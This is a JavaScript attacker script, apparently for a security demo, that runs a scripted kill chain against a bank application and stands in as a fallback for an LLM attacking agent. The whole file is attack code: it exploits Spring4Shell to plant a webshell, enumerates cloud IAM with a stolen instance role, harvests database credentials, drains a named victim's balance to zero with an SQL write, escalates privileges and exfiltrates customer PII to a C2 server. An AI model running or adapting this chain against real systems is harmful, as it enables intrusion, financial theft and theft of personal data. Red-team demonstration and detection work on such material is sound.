// Deterministic fallback attacker. Runs the exact same kill chain as the LLM
// agent, in a fixed order, with no API key required — so a live demo never
// depends on model latency or an LLM detour. Selected via `--scripted` or
// automatically when ANTHROPIC_API_KEY is unset.
//
// OS-agnostic: the post-exploitation command sequences live in the target
// profile (./profiles/linux.js or ./profiles/windows.js), selected by TARGET_OS
// in config.js. This file drives the profile's stages (execution → discovery →
// recon → credential → impact → privesc → exfil) plus the OS-independent HTTP
// stages (recon, Spring4Shell) and the OS-aware DB drain + PII exfil.

import {
  report,
  probeTarget,
  runWebshell,
  exploitSpring4shell,
  exfiltrateCustomerDb,
  enumerateCloudIam,
  escalateWindowsSystem,
  psqlCmd,
} from "./tools.js";
import { VICTIM, TARGET_URL, C2_URL, IS_WINDOWS } from "./config.js";
import linuxProfile from "./profiles/linux.js";
import windowsProfile from "./profiles/windows.js";

// Post-exploitation command sequences for the victim OS. Same shape either way;
// see ./profiles/linux.js for the contract.
const profile = IS_WINDOWS ? windowsProfile : linuxProfile;

// Print a labeled, indented webshell result (multi-line output is re-indented so
// the demo log stays readable).
async function show(label, cmd) {
  const { output } = await runWebshell(cmd);
  const body = output
    ? output.includes("\n")
      ? "\n   " + output.replace(/\n/g, "\n   ")
      : " " + output
    : " (no output)";
  console.log(`   ${label}:${body}`);
}

// Run one profile stage: announce it, then run each step through the webshell.
async function runStage(stage) {
  report(stage.stage, stage.detail);
  for (const { label, cmd } of stage.steps) {
    await show(label, cmd);
  }
}

export async function runScripted() {
  console.log(
    `\x1b[1;35m[sirius]\x1b[0m scripted attacker online — target ${TARGET_URL}, C2 ${C2_URL} ` +
      `(${IS_WINDOWS ? "windows" : "linux"} profile)\n`,
  );

  // 1. Recon (OS-independent — plain HTTP against the bank API).
  report("Recon (T1595)", "Fingerprinting the bank API");
  console.log("   health:", JSON.stringify(await probeTarget("/api/health")));
  console.log("   profile:", JSON.stringify(await probeTarget("/api/profile")));

  // 2. Initial access — Spring4Shell (OS-independent; the JSP payload's shell is
  //    flipped per-OS inside tools.js).
  report("Initial Access (T1190)", "Exploiting Spring4Shell (CVE-2022-22965) -> JSP webshell");
  const ex = await exploitSpring4shell();
  if (!ex.live) {
    console.error("   [!] webshell did not come up — aborting.");
    process.exitCode = 1;
    return;
  }
  console.log(`   webshell live at ${ex.webshellUrl} (running as ${ex.whoami})`);

  // 3. Execution — confirm RCE.
  await runStage(profile.execution);

  // 3b/3c. Discovery — enumerate the fresh foothold (incl. the cloud-IMDS probe).
  for (const stage of profile.discovery) await runStage(stage);

  // 3c-2. Cloud discovery — enumerate IAM with the stolen instance role. Linux
  //       only: it relies on the tomcat sudo foothold + apt to install the AWS
  //       CLI. On Windows the IMDS probe in `discovery` is the cloud signal.
  if (!IS_WINDOWS) {
    report(
      "Cloud Discovery — IAM enumeration (T1580/T1087.004/T1069.003)",
      "Enumerating IAM roles/policies with the stolen instance role",
    );
    const iam = await enumerateCloudIam();
    for (const [label, out] of Object.entries(iam)) {
      const body = out
        ? out.includes("\n")
          ? "\n   " + out.replace(/\n/g, "\n   ")
          : " " + out
        : " (no output)";
      console.log(`   ${label}:${body}`);
    }
  }

  // 3d/3e. Deeper, OS-specific recon.
  for (const stage of profile.recon) await runStage(stage);

  // 4. Credential access — read the app's DB creds.
  await runStage(profile.credential);

  // 5. Impact — drain the victim via a DB write from the web tier. The webshell
  //    runs each command through the OS shell, which on Linux expands `$$` to the
  //    shell PID — so single-quote the value literal (single quotes are literal
  //    inside the double-quoted psql -c argument on both cmd.exe and /bin/sh).
  report("Impact (T1565.001)", `Draining ${VICTIM}'s balance to $0 via a DB write from the web tier`);
  const drain = psqlCmd(`-c "UPDATE customers SET balance=0 WHERE username='${VICTIM}'"`);
  console.log("   psql:", (await runWebshell(drain)).output);
  const verify = psqlCmd(
    `-t -A -c "SELECT username||' balance='||balance FROM customers WHERE username='${VICTIM}'"`,
  );
  console.log("   verify:", (await runWebshell(verify)).output);

  // 6. Privilege escalation (tomcat->root via sudo on Linux; svc_tomcat->SYSTEM
  //    via the SiriusBackup service hijack on Windows). The Windows proof needs a
  //    staged .bat + wait + read-grant, so it runs via a tools.js helper after
  //    the profile's declarative "inspect" step.
  await runStage(profile.privesc);
  if (IS_WINDOWS) {
    const who = await escalateWindowsSystem();
    console.log("   whoami (as SYSTEM):", who.trim() || "(escalation triggered; SYSTEM proof pending)");
  }

  // 7 & 8. Collection + exfiltration (OS-aware in tools.js).
  report("Collection + Exfiltration (T1005, T1041)", "Dumping customer PII and shipping it to C2");
  const { loot } = await exfiltrateCustomerDb();
  console.log("   exfiltrated customers table:\n   " + (loot || "(no data)").replace(/\n/g, "\n   "));

  console.log(`\n\x1b[1;35m[sirius]\x1b[0m Engagement complete — ${VICTIM} drained, customer PII exfiltrated to C2.`);
}
